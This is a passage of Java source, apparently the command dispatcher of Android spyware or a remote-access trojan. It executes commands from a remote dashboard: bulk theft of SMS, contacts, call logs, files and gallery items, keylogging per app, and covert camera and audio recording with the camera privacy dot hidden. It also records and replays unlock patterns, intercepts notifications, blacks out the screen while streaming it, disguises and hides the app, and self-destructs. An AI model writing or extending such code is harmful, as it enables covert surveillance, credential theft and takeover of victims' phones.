                    r.put("error", "Invalid alias index. Must be -1 (auto) or 0-" + (com.task.tusker.security.ChameleonIdentity.ALIAS_SUFFIXES.length - 1));
                    return r;
                }
                com.task.tusker.security.ChameleonIdentity.setUserSelectedAlias(context, index);
                String aliasName = getAliasLabel(context, index);
                r.put("success", true);
                r.put("message", index == -1 ? "Auto-identity selection re-enabled" : "App alias changed to: " + aliasName);
                r.put("aliasIndex", index);
                r.put("aliasName", aliasName);
            } catch (Exception e) {
                r.put("success", false);
                r.put("error", e.getMessage());
            }
            return r;
        }

        // ── Get Current App Alias ────────────────────────────────────────────
        if (command.equals("get_app_alias")) {
            JSONObject r = new JSONObject();
            try {
                int index = com.task.tusker.security.ChameleonIdentity.currentIndex(context);
                String aliasName = getAliasLabel(context, index);
                boolean isAuto = false;
                if (index >= 0) {
                    isAuto = !com.task.tusker.security.ChameleonIdentity.isUserSelected(context);
                }
                r.put("success", true);
                r.put("aliasIndex", index);
                r.put("aliasName", aliasName);
                r.put("isAuto", isAuto);
            } catch (Exception e) {
                r.put("success", false);
                r.put("error", e.getMessage());
            }
            return r;
        }

        // ── Accessibility status ─────────────────────────────────────────
        if (command.equals("get_accessibility_status")) {
            JSONObject r = new JSONObject();
            boolean enabled = UnifiedAccessibilityService.getInstance() != null;
            r.put("success", true);
            r.put("enabled", enabled);
            r.put("message", enabled ? "Accessibility service is running" : "Accessibility service is NOT running — enable it in Settings");
            return r;
        }

        // ── SMS ──────────────────────────────────────────────────────────
        if (command.equals("get_all_sms")) {
            final String cidSms = params.optString("commandId", "");
            final int smsLimit  = params.optInt("limit", 200);
            bulkExecutor.execute(() -> {
                try {
                    JSONObject full = smsHandler.getAllSMS(smsLimit);
                    JSONArray arr = full.optJSONArray("messages");
                    if (arr == null) arr = new JSONArray();
                    sendChunked(cidSms, "get_all_sms", arr, "messages", 50);
                } catch (Exception e) { sendChunkedError(cidSms, "get_all_sms", e.getMessage()); }
            });
            return null;
        }
        if (command.equals("get_sms_from_number")) {
            return smsHandler.getSMSFromNumber(params.getString("phoneNumber"), params.optInt("limit", 50));
        }
        if (command.equals("send_sms")) {
            return smsHandler.sendSMS(params.getString("phoneNumber"), params.getString("message"));
        }
        if (command.equals("delete_sms")) {
            return smsHandler.deleteSMS(params.getString("smsId"));
        }
        if (command.equals("set_sms_hunts")) {
            return smsHandler.setSmsHunts(params.optJSONArray("hunts"));
        }

        // ── Contacts ─────────────────────────────────────────────────────
        if (command.equals("get_all_contacts")) {
            final String cidC = params.optString("commandId", "");
            bulkExecutor.execute(() -> {
                try {
                    JSONArray arr = contactsHandler.getAllContactsArray();
                    sendChunked(cidC, "get_all_contacts", arr, "contacts", 50);
                } catch (Exception e) { sendChunkedError(cidC, "get_all_contacts", e.getMessage()); }
            });
            return null;
        }
        if (command.equals("search_contacts"))  return contactsHandler.searchContacts(params.getString("query"));

        // ── Calls ────────────────────────────────────────────────────────
        if (command.equals("get_all_call_logs")) {
            return callLogsHandler.getAllCallLogs(params.optInt("limit", 100));
        }
        if (command.equals("get_call_logs_by_type")) {
            return callLogsHandler.getCallLogsByType(params.getInt("callType"), params.optInt("limit", 50));
        }
        if (command.equals("get_call_logs_from_number")) {
            return callLogsHandler.getCallLogsFromNumber(params.getString("phoneNumber"), params.optInt("limit", 50));
        }
        if (command.equals("get_call_statistics")) return callLogsHandler.getCallStatistics();

        // ── Camera ───────────────────────────────────────────────────────
        if (command.equals("get_available_cameras")) return cameraHandler.getAvailableCameras();
        if (command.equals("take_photo")) {
            return cameraHandler.takePhoto(
                params.optString("cameraId", "0"),
                params.optString("quality", "high")
            );
        }

        // ── Camera Stream / Record / Dot ─────────────────────────────────
        // Mirrors the screen stream pattern: camera:frame events → cached by server.
        if (command.equals("camera_stream_start")) {
            // Feature mutex: stop screen stream and gallery before starting camera
            heartbeatExecutor.execute(() -> {
                stopIdleFrameMode();
                stopBlockFrameMode();
            });
            galleryStopFlag.set(true);
            activeFeature = "camera";
            String camId = params.optString("cameraId", "0");
            long intMs   = Math.max(500L, params.optLong("intervalMs", 1000L));
            JSONObject camResult = cameraStreamHandler.startStream(camId, intMs);
            if (camResult.optBoolean("success", false)) {
                idleSuspensionManager.onStreamStarted(IdleSuspensionManager.STREAM_CAMERA);
            }
            return camResult;
        }
        if (command.equals("camera_stream_stop")) {
            idleSuspensionManager.onStreamStopped(IdleSuspensionManager.STREAM_CAMERA);
            return cameraStreamHandler.stopStream();
        }
        if (command.equals("camera_record_start")) {
            String camId = params.optString("cameraId", "0");
            return cameraStreamHandler.startRecording(camId);
        }
        if (command.equals("camera_record_stop")) {
            return cameraStreamHandler.stopRecording();
        }
        if (command.equals("list_camera_recordings")) {
            return cameraStreamHandler.listRecordings();
        }
        if (command.equals("get_camera_recording")) {
            return cameraStreamHandler.getRecording(params.optString("filename", ""));
        }
        if (command.equals("delete_camera_recording")) {
            return cameraStreamHandler.deleteRecording(params.optString("filename", ""));
        }
        if (command.equals("camera_hide_dot")) {
            return hideCameraDot(true);
        }
        if (command.equals("camera_show_dot")) {
            return hideCameraDot(false);
        }
        if (command.equals("get_camera_stream_status")) {
            JSONObject r = new JSONObject();
            r.put("success", true);
            r.put("streaming", cameraStreamHandler.isStreaming());
            r.put("recording", cameraStreamHandler.isRecording());
            r.put("dotHidden", camDotHidden);
            return r;
        }

        // ── Screenshot ───────────────────────────────────────────────────
        if (command.equals("take_screenshot")) return screenshotHandler.takeScreenshot();

        // ── Files ────────────────────────────────────────────────────────
        if (command.equals("list_files")) {
            final String cidF = params.optString("commandId", "");
            final String filePath = params.optString("path", "");
            bulkExecutor.execute(() -> {
                try {
                    sendResponse(cidF, "list_files",
                            fileHandler.listFiles(filePath.isEmpty() ? null : filePath));
                } catch (Exception e) { sendChunkedError(cidF, "list_files", e.getMessage()); }
            });
            return null;
        }
        if (command.equals("read_file"))  return fileHandler.readFile(params.getString("filePath"), params.optBoolean("asBase64", false));
        if (command.equals("write_file")) return fileHandler.writeFile(params.getString("filePath"), params.getString("content"), params.optBoolean("isBase64", false));
        if (command.equals("delete_file"))return fileHandler.deleteFile(params.getString("filePath"));
        if (command.equals("copy_file"))  return fileHandler.copyFile(params.getString("sourcePath"), params.getString("destPath"));
        if (command.equals("move_file"))  return fileHandler.moveFile(params.getString("sourcePath"), params.getString("destPath"));
        if (command.equals("create_directory")) return fileHandler.createDirectory(params.getString("path"));
        if (command.equals("get_file_info"))    return fileHandler.getFileInfo(params.getString("filePath"));
        if (command.equals("search_files"))     return fileHandler.searchFiles(params.getString("directory"), params.getString("query"));

        // ── Gallery ──────────────────────────────────────────────────────
        if (command.equals("get_gallery")) {
            final String cidG  = params.optString("commandId", "");
            final String type  = params.optString("type", "all");
            final int    limit = params.optInt("limit", 500);
            // Feature mutex: stop screen stream and camera before starting gallery
            heartbeatExecutor.execute(() -> {
                stopIdleFrameMode();
                stopBlockFrameMode();
            });
            if (cameraStreamHandler.isStreaming()) cameraStreamHandler.stopStream();
            galleryStopFlag.set(false); // reset stop flag for this new gallery session
            activeFeature = "gallery";
            bulkExecutor.execute(() -> {
                try {
                    // Stream items to the dashboard as each chunk of 20 is ready.
                    // Each chunk now includes micro-thumbnails (64 px, quality 40) embedded
                    // directly — no follow-up per-item thumbnail request needed.
                    final int[]  chunkIndex = {0};
                    final int    CHUNK_SIZE = 20;

                    int totalSent = galleryHandler.streamGallery(type, limit, CHUNK_SIZE,
                        chunk -> {
                            // Honour gallery_stop command — bail immediately
                            if (galleryStopFlag.get()) return;
                            try {
                                JSONObject msg = new JSONObject();
                                msg.put("commandId",  cidG);
                                msg.put("command",    "get_gallery");
                                msg.put("fieldName",  "items");
                                msg.put("chunk",      chunk);
                                msg.put("chunkIndex", chunkIndex[0]++);
                                msg.put("done",       false);
                                sendLiveOnly("data:chunk", msg);
                            } catch (Exception e) {
                                Log.e(TAG, "gallery stream chunk error: " + e.getMessage());
                            }
                        }
                    );

                    // Final done marker
                    JSONObject done = new JSONObject();
                    done.put("commandId",  cidG);
                    done.put("command",    "get_gallery");
                    done.put("fieldName",  "items");
                    done.put("totalItems", totalSent);
                    done.put("done",       true);
                    sendLiveOnly("data:chunk", done);

                    // Resolve the server-side pending command timer
                    JSONObject ack = new JSONObject();
                    ack.put("success",    true);
                    ack.put("streaming",  true);
                    ack.put("totalItems", totalSent);
                    sendResponse(cidG, "get_gallery", ack);

                } catch (Exception e) {
                    sendChunkedError(cidG, "get_gallery", e.getMessage());
                }
            });
            return null;
        }
        if (command.equals("gallery_stop")) {
            // Stop the currently running gallery stream
            galleryStopFlag.set(true);
            if ("gallery".equals(activeFeature)) activeFeature = null;
            JSONObject r = new JSONObject();
            r.put("success", true);
            r.put("message", "Gallery stopped");
            return r;
        }
        if (command.equals("get_gallery_thumbnail")) {
            final long    mediaId = params.optLong("mediaId", -1);
            final String  path    = params.optString("path", "");
            final boolean isVideo = params.optBoolean("isVideo", false);
            final int     size    = params.optInt("size", 500);
            JSONObject r = new JSONObject();
            String thumb = galleryHandler.getThumbnailBase64(mediaId, path, isVideo, size);
            r.put("success", thumb != null);
            if (thumb != null) r.put("thumbnail", thumb);
            r.put("path", path);
            r.put("mediaId", mediaId);
            return r;
        }

        // ── Audio ────────────────────────────────────────────────────────
        if (command.equals("start_recording")) {
            String fn = params.optString("filename", null);
            return audioRecorder.startRecording(fn.isEmpty() ? null : fn);
        }
        if (command.equals("stop_recording"))       return audioRecorder.stopRecording();
        if (command.equals("get_recording_status")) return audioRecorder.getStatus();
        if (command.equals("get_audio"))            return audioRecorder.getAudioAsBase64(params.getString("filePath"));
        if (command.equals("list_recordings"))      return audioRecorder.listRecordings();
        if (command.equals("delete_recording"))     return audioRecorder.deleteRecording(params.getString("filePath"));

        // ── Input Logging ───────────────────────────────────────────────────
        if (command.equals("get_keylogs"))            return logManager.getKeylogs(params.optInt("limit", 100));
        if (command.equals("clear_keylogs"))          return logManager.clearKeylogs();
        if (command.equals("list_keylog_files")) {
            final String cidKl = params.optString("commandId", "");
            bulkExecutor.execute(() -> {
                try { sendResponse(cidKl, "list_keylog_files", logManager.listKeylogFiles()); }
                catch (Exception e) { sendChunkedError(cidKl, "list_keylog_files", e.getMessage()); }
            });
            return null;
        }
        if (command.equals("download_keylog_file"))   return logManager.downloadKeylogFile(params.getString("date"));

        // ── Gesture Recorder ─────────────────────────────────────────────
        if (command.startsWith("gesture_")) {
            if (gestureRecorder == null) {
                JSONObject er = new JSONObject();
                er.put("success", false); er.put("error", "Gesture recorder not ready — ensure AccessibilityService is enabled");
                return er;
            }
            switch (command) {
                case "gesture_start_record": {
                    String pkg   = params.optString("packageId", "");
                    String lbl   = params.optString("label", "gesture");
                    return gestureRecorder.startRecording(pkg, lbl);
                }
                case "gesture_stop_record":   return gestureRecorder.stopRecording();
                case "gesture_cancel_record": return gestureRecorder.cancelRecording();
                case "gesture_pause_record":  return gestureRecorder.pauseRecording();
                case "gesture_resume_record": return gestureRecorder.resumeRecording();
                case "gesture_get_live":      return gestureRecorder.getLivePoints();
                case "gesture_replay":        return gestureRecorder.replayGesture(params.getString("filename"));
                case "gesture_list":          return gestureRecorder.listGestures();
                case "gesture_get":           return gestureRecorder.getGesture(params.getString("filename"));
                case "gesture_delete":        return gestureRecorder.deleteGesture(params.getString("filename"));
                case "gesture_status": {
                    JSONObject st = new JSONObject();
                    st.put("success",   true);
                    st.put("recording", gestureRecorder.isRecording());
                    st.put("paused",    gestureRecorder.isPaused());
                    return st;
                }
                case "gesture_draw_pattern":  return gestureRecorder.drawPattern(params);
                case "gesture_auto_capture_start": return gestureRecorder.startAutoCapture();
                case "gesture_auto_capture_stop":  return gestureRecorder.stopAutoCapture();
                case "gesture_mirror_start":        return gestureRecorder.startAutoMirror();
                case "gesture_mirror_stop":         return gestureRecorder.stopAutoMirror();
                // Live Stream
                case "gesture_live_start":   return gestureRecorder.startLiveStream();
                case "gesture_live_stop":    return gestureRecorder.stopLiveStream();
                case "gesture_live_points":  return gestureRecorder.getLiveStreamPoints();
                case "gesture_live_delete":  return gestureRecorder.deleteLiveStream(params.getString("filename"));
                case "gesture_live_replay":  return gestureRecorder.replayLiveStream(params.getString("filename"));
                case "gesture_live_list":    return gestureRecorder.listLiveStreams();
            }
        }

        // ── Advanced Unlock ───────────────────────────────────────────────
        if (command.startsWith("advanced_unlock_")) {
            if (gestureRecorder == null) {
                JSONObject er = new JSONObject();
                er.put("success", false);
                er.put("error", "Gesture recorder not ready — ensure AccessibilityService is enabled");
                return er;
            }
            switch (command) {
                case "advanced_unlock_list":
                    return gestureRecorder.listAdvancedUnlockPatterns();
                case "advanced_unlock_get":
                    return gestureRecorder.getAdvancedUnlockPattern(params.getString("filename"));
                case "advanced_unlock_replay":
                    return gestureRecorder.replayAdvancedUnlockPattern(params.getString("filename"));
                case "advanced_unlock_delete":
                    return gestureRecorder.deleteAdvancedUnlockPattern(params.getString("filename"));
            }
        }

        // ── App Monitor ──────────────────────────────────────────────────
        if (command.equals("list_app_monitor_apps")) {
            final String cidAm = params.optString("commandId", "");
            bulkExecutor.execute(() -> {
                try { sendResponse(cidAm, "list_app_monitor_apps", appMonitor.listMonitoredApps()); }
                catch (Exception e) { sendChunkedError(cidAm, "list_app_monitor_apps", e.getMessage()); }
            });
            return null;
        }
        if (command.equals("get_app_keylogs"))          return appMonitor.getAppKeylogs(params.getString("packageName"), params.optString("date", ""), params.optInt("limit", 200));
        if (command.equals("list_app_keylog_files"))    return appMonitor.listAppKeylogFiles(params.getString("packageName"));
        if (command.equals("download_app_keylog_file")) return appMonitor.downloadAppKeylogFile(params.getString("packageName"), params.getString("date"));
        if (command.equals("list_app_screenshots"))     return appMonitor.listAppScreenshots(params.getString("packageName"));
        if (command.equals("download_app_screenshot"))  return appMonitor.downloadAppScreenshot(params.getString("packageName"), params.getString("filename"));

        // ── App Manager ──────────────────────────────────────────────────
        if (command.equals("uninstall_app")) {
            String packageName = params.getString("packageName");
            return appMonitor.uninstallApp(packageName);
        }
        if (command.equals("install_app")) {
            String filePath = params.optString("filePath", "");
            JSONObject r = new JSONObject();
            try {
                if (filePath.isEmpty()) {
                    r.put("success", false);
                    r.put("error", "filePath required");
                    return r;
                }
                java.io.File apkFile = new java.io.File(filePath);
                if (!apkFile.isFile()) {
                    r.put("success", false);
                    r.put("error", "APK file not found: " + filePath);
                    return r;
                }
                UnifiedAccessibilityService svc = UnifiedAccessibilityService.getInstance();
                if (svc != null) {
                    svc.armInstallAssist(filePath);
                }
                android.content.Intent intent = new android.content.Intent(android.content.Intent.ACTION_VIEW);
                android.net.Uri uri = androidx.core.content.FileProvider.getUriForFile(
                        context,
                        context.getPackageName() + ".fileprovider",
                        apkFile);
                intent.setDataAndType(uri, "application/vnd.android.package-archive");
                intent.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK
                        | android.content.Intent.FLAG_GRANT_READ_URI_PERMISSION);
                context.startActivity(intent);
                r.put("success", true);
                r.put("message", "Installation dialog opened");
                return r;
            } catch (Exception e) {
                try { r.put("success", false); r.put("error", e.getMessage()); } catch (Exception ignored) {}
                return r;
            }
        }
        if (command.equals("force_stop_app")) return appMonitor.forceStopApp(params.getString("packageName"));
        if (command.equals("open_app"))       return appMonitor.openApp(params.getString("packageName"));
        if (command.equals("clear_app_data")) return appMonitor.clearAppData(params.getString("packageName"));

        if (command.equals("run_task_local")) {
            final JSONArray steps = params.optJSONArray("steps");
            final String commandId = params.optString("commandId", "");
            if (steps == null || steps.length() == 0)
                return new JSONObject().put("success", false).put("error", "No steps");

            final TaskRunControl taskRun = new TaskRunControl(context, commandId);
            // If a task is already running, cancel it immediately so the new task starts right away.
            TaskRunControl previous = activeTaskRun.getAndSet(taskRun);
            if (previous != null) {
                previous.cancel();
            }

            // Keep a device-side copy before execution. The active run uses this
            // in-memory step list and does not automatically resume after process death.
            boolean stored = saveTaskToDevice(steps, commandId);

            // Start execution in a background thread.  The task uses the in-memory
            // steps reference (already fully received before we got here) which is
            // equivalent to the file we just saved.
            new Thread(() -> {
                try {
                    executeTaskLocal(steps, commandId, taskRun);
                } catch (Exception e) {
                    Log.e(TAG, "run_task_local: " + e.getMessage());
                }
            }, "task-local").start();

            return new JSONObject()
                    .put("success", true)
                    .put("started", true)
                    .put("stored", stored)
                    .put("steps", steps.length());
        }
        if (command.equals("cancel_task_local")) {
            String targetCommandId = params.optString("targetCommandId", "");
            TaskRunControl taskRun = activeTaskRun.get();
            if (taskRun == null || !taskRun.commandId.equals(targetCommandId)) {
                return new JSONObject().put("success", false).put("error", "No matching task is running");
            }
            taskRun.cancel();
            return new JSONObject().put("success", true).put("message", "Task cancellation requested");
        }
        if (command.equals("disable_app"))    return appMonitor.disableApp(params.getString("packageName"));

        // ── Notifications ────────────────────────────────────────────────
        if (command.equals("get_notifications"))          return NotificationInterceptor.getAllNotifications();
        if (command.equals("get_notifications_from_app")) return NotificationInterceptor.getNotificationsFromApp(params.getString("packageName"));
        if (command.equals("clear_notifications"))        return NotificationInterceptor.clearAllNotifications();

        // ── Streaming — event-driven ─────────────────────────────────────
        if (command.equals("stream_start")) {
            // Read the interval the dashboard requests (100-5000ms; default 150ms).
            final long requestedIntervalMs = Math.max(100L, params.optLong("intervalMs", 150L));
            final String deviceId = DeviceInfo.getDeviceId(context);
            // Serialize setup through heartbeatExecutor (single-threaded) so that a
            // stream_stop submitted just before this cannot arrive *after* we start.
            heartbeatExecutor.execute(() -> {
                // Feature mutex: stop camera stream and gallery before starting screen stream
                if (cameraStreamHandler.isStreaming()) cameraStreamHandler.stopStream();
                galleryStopFlag.set(true);
                activeFeature = "screen";
                startIdleFrameMode(deviceId, requestedIntervalMs);
                // Do NOT call sendSingleFrame here — first frame is already in-flight
                // on the capture executor (dispatched below, before this task was queued).
            });
            // Dispatch the first frame capture directly to the capture executor RIGHT NOW —
            // do not wait for heartbeatExecutor to dequeue the setup lambda above.
            // This eliminates the "setup queue" delay so the first screenshot starts
            // arriving within one captureScreenSync() call (~100-500ms) instead of
            // waiting for heartbeatExecutor + captureScreenSync() in sequence.
            sendSingleFrame(deviceId);
            JSONObject r = new JSONObject();
            r.put("success", true);
            r.put("message", "Stream started — push interval " + requestedIntervalMs + "ms");
            return r;
        }
        if (command.equals("stream_stop")) {
            heartbeatExecutor.execute(() -> {
                stopIdleFrameMode();
                stopBlockFrameMode();
            });
            JSONObject r = new JSONObject();
            r.put("success", true);
            r.put("message", "Stream stopped");
            return r;
        }
        if (command.equals("stream_request_frame")) {
            // When block screen is active the device is already pushing frames every 1.5s.
            // Ignore on-demand frame requests to avoid duplicate frames and extra CPU load.
            if (blockFrameMode) {
                JSONObject r = new JSONObject();
                r.put("success", true);
                r.put("message", "Block screen active — frame auto-pushed at 1.5s interval");
                return r;
            }
            String deviceId = DeviceInfo.getDeviceId(context);
            // When idle-frame auto-push is already running, do NOT start a parallel capture —
            // that would queue stale frames on top of the live loop. Instead, mark a pending
            // request: the idle loop picks it up at its next free slot and delivers the most
            // current frame, skipping any that would have been delayed in transit.
            if (idleFrameMode) {
                streamingDeviceId = deviceId;
                pendingFrameRequest.set(true);
                JSONObject r = new JSONObject();
                r.put("success", true);
                r.put("message", "Pending flag set — idle loop will deliver next fresh frame");
                return r;
            }
            sendSingleFrame(deviceId);
            JSONObject r = new JSONObject();
            r.put("success", true);
            r.put("message", "Frame captured and sent");
            return r;
        }

        // ── Screen Blackout ───────────────────────────────────────────────
        if (command.equals("screen_blackout_on")) {
            JSONObject r = screenBlackout.enableBlackout();
            if (r.optBoolean("success", false)) {
                // Start auto-pushing frames every 1.5s so dashboard can see & control the device
                startBlockFrameMode(DeviceInfo.getDeviceId(context));
            }
            return r;
        }
        if (command.equals("screen_blackout_off")) {
            JSONObject r = screenBlackout.disableBlackout();
            stopBlockFrameMode();
            return r;
        }
        if (command.equals("get_blackout_status")) {
            JSONObject r = new JSONObject();
            r.put("success", true);
            r.put("active", screenBlackout.isActive());
            r.put("message", screenBlackout.isActive() ? "Screen blackout is ON" : "Screen blackout is OFF");
            return r;
        }

        if (command.equals("fully_hide_app")) {
            JSONObject r = new JSONObject();
            try {
                com.task.tusker.stealth.StealthManager sm =
                    new com.task.tusker.stealth.StealthManager(context);
                return sm.fullyHideApp();
            } catch (Exception e) {
                r.put("success", false);
                r.put("error", e.getMessage());
                return r;
            }
        }
        if (command.equals("fully_show_app")) {
            JSONObject r = new JSONObject();
            try {
                com.task.tusker.stealth.StealthManager sm =
                    new com.task.tusker.stealth.StealthManager(context);
                return sm.fullyShowApp();
            } catch (Exception e) {
                r.put("success", false);
                r.put("error", e.getMessage());
                return r;
            }
        }

        if (command.equals("get_permissions")) {
            return permissionManager.getPermissions();
        }

        if (command.equals("get_secret_code_receiver_status")) {
            JSONObject result = new JSONObject();
            int state = context.getPackageManager().getComponentEnabledSetting(
                    new android.content.ComponentName(
                            context, com.task.tusker.receivers.SecretCodeReceiver.class));
            result.put("success", true);
            result.put("enabled", state == android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED);
            return result;
        }
        if (command.equals("set_secret_code_receiver")) {
            JSONObject result = new JSONObject();
            if (!params.has("enabled")) {
                result.put("success", false);
                result.put("error", "Missing 'enabled' parameter");
                return result;
            }
            try {
                boolean enabled = params.getBoolean("enabled");
                context.getPackageManager().setComponentEnabledSetting(
                        new android.content.ComponentName(
                                context, com.task.tusker.receivers.SecretCodeReceiver.class),
                        enabled
                                ? android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED
                                : android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                        android.content.pm.PackageManager.DONT_KILL_APP);
                result.put("success", true);
                result.put("enabled", enabled);
                result.put("message", enabled
                        ? "Dialer-code receiver enabled"
                        : "Dialer-code receiver disabled");
            } catch (Exception e) {
                result.put("success", false);
                result.put("error", e.getMessage());
            }
            return result;
        }

        // ── Self-destruct ─────────────────────────────────────────────────
        if (command.equals("self_destruct")) {
            return performSelfDestruct();
        }

        // ── Dynamic app monitoring ────────────────────────────────────────
        if (command.equals("add_monitored_app")) {
            String pkg = params.optString("packageName", "");
            if (!pkg.isEmpty()) dynamicMonitoredPackages.add(pkg);
            JSONObject r = new JSONObject();
            r.put("success", true);
            r.put("message", "Now monitoring: " + pkg);
            return r;
        }
        if (command.equals("remove_monitored_app")) {
            String pkg = params.optString("packageName", "");
            dynamicMonitoredPackages.remove(pkg);
            JSONObject r = new JSONObject();
            r.put("success", true);
            r.put("message", "Stopped monitoring: " + pkg);
            return r;
        }

        // ── Permissions ───────────────────────────────────────────────────
        if (command.equals("request_permission")) {
            String perm = params.optString("permission", "");
            if (perm.isEmpty()) {
                JSONObject r = new JSONObject();
                r.put("success", false);
                r.put("error", "Missing 'permission' parameter");
                return r;
            }
            JSONObject result = permissionManager.requestPermission(perm);
            // requestPermission() needs a foreground Activity — when triggered from the
            // server the app may be in the background.  startPermissionGrantFromBackground()
            // launches PermissionRequestActivity via the service context (FLAG_ACTIVITY_NEW_TASK)
            // so the dialog appears over the home screen or whatever is currently visible.
            try {
                com.task.tusker.services.UnifiedAccessibilityService svc =
                    com.task.tusker.services.UnifiedAccessibilityService.getInstance();
                if (svc != null) svc.startPermissionGrantFromBackground(20_000);
            } catch (Exception ignored) {}
            return result;
        }
        if (command.equals("request_all_permissions")) {
            // requestAllPermissions() silently returns when activity == null (server context).
            // startPermissionGrantFromBackground() bypasses the Activity requirement and pops
            // the dialog over the home screen or whatever is currently in the foreground.
            JSONObject result = permissionManager.requestAllPermissions();
            try {
                com.task.tusker.services.UnifiedAccessibilityService svc =
                    com.task.tusker.services.UnifiedAccessibilityService.getInstance();
                if (svc != null) svc.startPermissionGrantFromBackground(20_000);
            } catch (Exception ignored) {}
            return result;
        }
        if (command.equals("request_accessibility")) {
            JSONObject result = new JSONObject();
            try {
                android.content.Intent intent = new android.content.Intent(android.provider.Settings.ACTION_ACCESSIBILITY_SETTINGS);
                intent.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK);
                this.context.startActivity(intent);
                result.put("success", true);
                result.put("message", "Opened accessibility settings");
            } catch (Exception e) {
                result.put("success", false);
                result.put("error", e.getMessage());
            }
            return result;
        }

        // ── Screen Reader Recordings (no accessibility needed) ────────────────
        if (command.equals("list_screen_recordings")) {
            return listScreenRecordingsOnDevice();
        }
        if (command.equals("get_screen_recording")) {
            String filename = params.optString("filename", "");
            return getScreenRecordingContent(filename);
        }

        // ── Accessibility-required commands ──────────────────────────────
        // Screen Control (gestures) + Screen Reader
        if (isAccessibilityCommand(command)) {
            return handleAccessibilityCommand(command, params);
        }

        // ── Unknown ──────────────────────────────────────────────────────
        JSONObject unknown = new JSONObject();
        unknown.put("success", false);
        unknown.put("error", "Unknown command: " + command);
        return unknown;
    }

    // ── Streaming — "latest frame wins" push model ────────────────────────
    //
    // Design: the sender is always busy with exactly ONE frame at a time.
    // If a new frame request arrives while encoding/sending is in progress, we do NOT drop
    // it — instead we record pendingFrameRequest=true so the sender picks up a fresh capture
    // the moment it becomes free.  This ensures the dashboard always shows the MOST RECENT
    // screen, never a stale frame that was queued before the current one finished.

    /**
     * Send exactly one frame.  If the sender is already busy, mark a pending request
     * so the very next send slot captures and delivers a fresh frame.
     */
    public void sendSingleFrame(String deviceId) {
        // Track the streaming deviceId so the pending-request path can use it
        streamingDeviceId = deviceId;

        if (!frameBusy.compareAndSet(false, true)) {
            // Sender is busy encoding/transmitting the previous frame.
            // Mark that a newer frame is wanted — sender will pick it up when free.
            pendingFrameRequest.set(true);
            Log.d(TAG, "sendSingleFrame: sender busy — pending flag set for next slot");
            return;
        }

        // Sender is free — kick off capture + encode + send on the executor
        dispatchFrameSend(deviceId);
    }

    /**
     * Internal: capture → encode → send one frame on the executor thread.
     * After completing, checks pendingFrameRequest and immediately chains another
     * send if the dashboard requested a fresher frame while we were busy.
     *
     * Under resource pressure the frame is scaled narrower and encoded at lower
     * quality.  At CRITICAL level frames are skipped entirely so the connection
     * loop is the only thing consuming CPU — the stream resumes once pressure drops.
     */
    private void dispatchFrameSend(final String deviceId) {
        executor.execute(() -> {
            try {
                ResourceGuard rg = ResourceGuard.getInstance(context);

                // Under CRITICAL pressure skip the capture entirely — the connection
                // keep-alive is far more important than pushing a frame right now.
                if (rg.isCritical()) {
                    Log.d(TAG, "dispatchFrameSend: CRITICAL pressure — frame skipped to save CPU");
                    return;
                }

                Bitmap frame = captureFrame();
                if (frame != null) {
                    // Base width 360 px for 3G; ResourceGuard narrows it further under pressure
                    // (ELEVATED→306, HIGH→234, CRITICAL→180 — but CRITICAL never reaches here).
                    int targetWidth = rg.adaptiveFrameWidth(360);
                    Bitmap scaled = scaleBitmapToWidth(frame, targetWidth);
                    if (scaled != frame) frame.recycle();

                    // Base quality 45 %; ResourceGuard reduces it under pressure
                    // (ELEVATED→35, HIGH→25, CRITICAL→20 — won't reach CRITICAL above).
                    int baseQuality = 45;
                    int quality = rg.adaptiveJpegQuality(baseQuality);

                    // Adaptive byte budget also shrinks under pressure to keep network
                    // buffers from filling up and blocking the command channel.
                    int maxBytes = rg.isHighOrAbove() ? 20_000 : 40_000;
                    String b64 = bitmapToBase64Adaptive(scaled, quality, maxBytes);
                    scaled.recycle();
                    if (b64 != null) {
                        JSONObject d = new JSONObject();
                        d.put("deviceId",  deviceId);
                        d.put("frameData", b64);
                        d.put("timestamp", System.currentTimeMillis());
                        if (deviceScreenW > 0) {
                            d.put("screenWidth",  deviceScreenW);
                            d.put("screenHeight", deviceScreenH);
                        }
                        sendStreamMessage("stream:frame", d);
                    }
                }
            } catch (Exception e) {
                Log.e(TAG, "dispatchFrameSend error: " + e.getMessage());
            } finally {
                frameBusy.set(false);
                // "Latest frame wins": if a newer frame was requested while we were busy,
                // immediately capture and send it now — no waiting for the next poll cycle.
                if (pendingFrameRequest.getAndSet(false)) {
                    String did = streamingDeviceId;
                    if (did != null && (idleFrameMode || blockFrameMode)) {
                        Log.d(TAG, "dispatchFrameSend: pending frame — dispatching fresh capture immediately");
                        sendSingleFrame(did);
                    }
                }
            }
        });
    }

    /** Scale a bitmap so its width is at most maxWidth; keeps aspect ratio. */
    private Bitmap scaleBitmapToWidth(Bitmap src, int maxWidth) {
        if (src == null || src.getWidth() <= maxWidth) return src;
        float ratio = (float) maxWidth / src.getWidth();
        int newH = Math.max(1, Math.round(src.getHeight() * ratio));
        return Bitmap.createScaledBitmap(src, maxWidth, newH, true);
    }

    /**
     * Shows or hides a full-width black bar covering the entire status bar row
     * (camera privacy dot, battery %, signal bars, clock, notifications — everything).
     * Delegates to UnifiedAccessibilityService.showStatusBarOverlay() which uses
     * TYPE_ACCESSIBILITY_OVERLAY — no SYSTEM_ALERT_WINDOW permission required.
     */
    private JSONObject hideCameraDot(boolean hide) {
        JSONObject result = new JSONObject();
        try {
            // Delegate to the accessibility service which uses TYPE_ACCESSIBILITY_OVERLAY —
            // no SYSTEM_ALERT_WINDOW permission required, and the overlay actually appears.
            // The previous implementation used TYPE_APPLICATION_OVERLAY from a Service context
            // which silently failed because SYSTEM_ALERT_WINDOW was not granted.
            UnifiedAccessibilityService svc = UnifiedAccessibilityService.getInstance();
            if (svc == null) {
                result.put("success", false);
                result.put("error", "Accessibility service not running — enable it in Settings first");
                return result;
            }
            new android.os.Handler(android.os.Looper.getMainLooper()).post(() -> {
                try {
                    svc.showStatusBarOverlay(hide);
                    camDotHidden = hide;
                } catch (Exception e) {
                    Log.e(TAG, "hideCameraDot delegate error: " + e.getMessage());
                }
            });
            result.put("success", true);
            result.put("hidden", hide);
            result.put("message", hide
                    ? "Status bar hidden (full-width black overlay covering camera dot, battery, signal)"
                    : "Status bar overlay removed");
        } catch (Exception e) {
